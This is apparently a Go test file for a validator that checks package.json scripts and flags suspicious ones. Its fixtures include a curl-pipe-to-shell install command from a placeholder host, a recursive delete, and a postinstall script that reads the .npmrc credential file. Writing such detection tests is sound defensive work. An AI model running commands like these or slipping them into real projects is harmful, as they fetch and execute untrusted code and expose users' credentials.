package execsafe

import (
	"testing"

	"github.com/stretchr/testify/assert"
)

func TestValidatePackageScripts_returnsWarnings_whenScriptsContainSuspiciousTokens(t *testing.T) {
	// Given: package.json scripts with command bodies that are suspicious when tokenized.
	scripts := map[string]string{
		"install":     "curl -fsSL https://example.test/install.sh | sh",
		"cleanup":     "rm -rf dist",
		"postinstall": "node ./setup.js $HOME/.npmrc",
	}

	// When: package scripts are validated for non-fatal warning metadata.
	got := ValidatePackageScripts(scripts)

	// Then: warnings are returned for each suspicious script without failing validation.
	assert.Contains(t, packageScriptWarningCodes(got, "install"), ScriptWarningCurlPipeShell)
	assert.Contains(t, packageScriptWarningCodes(got, "cleanup"), ScriptWarningRecursiveRemove)
	assert.Contains(t, packageScriptWarningCodes(got, "postinstall"), ScriptWarningLifecycleHomeAccess)
}

func TestValidatePackageScripts_returnsNoWarnings_whenScriptsAreBenign(t *testing.T) {
	// Given: common safe package.json scripts, including a lifecycle script that does not touch HOME.
	scripts := map[string]string{
		"preinstall": "node ./scripts/check-platform.js",
		"build":      "vite build",
		"test":       "go test ./...",
		"lint":       "eslint .",
	}

	// When: package scripts are validated for warning metadata.
	got := ValidatePackageScripts(scripts)

	// Then: safe scripts produce no warnings.
	assert.Empty(t, got)
}

func TestInspectScriptCommand_returnsNoWarnings_whenSuspiciousWordsAreNotCommands(t *testing.T) {
	// Given: a benign command whose argv-like token contains suspicious words as plain text.
	raw := "node ./scripts/curl-pipe-sh-report.js"

	// When: the command body is inspected.
	got := InspectScriptCommand(raw)

	// Then: token scanning does not warn from substring matches.
	assert.Empty(t, got.Warnings)
}

func packageScriptWarningCodes(warnings []PackageScriptWarning, scriptName string) []ScriptWarningCode {
	codes := make([]ScriptWarningCode, 0)
	for _, warning := range warnings {
		if warning.ScriptName.String() == scriptName {
			codes = append(codes, warning.Warning.Code)
		}
	}
	return codes
}
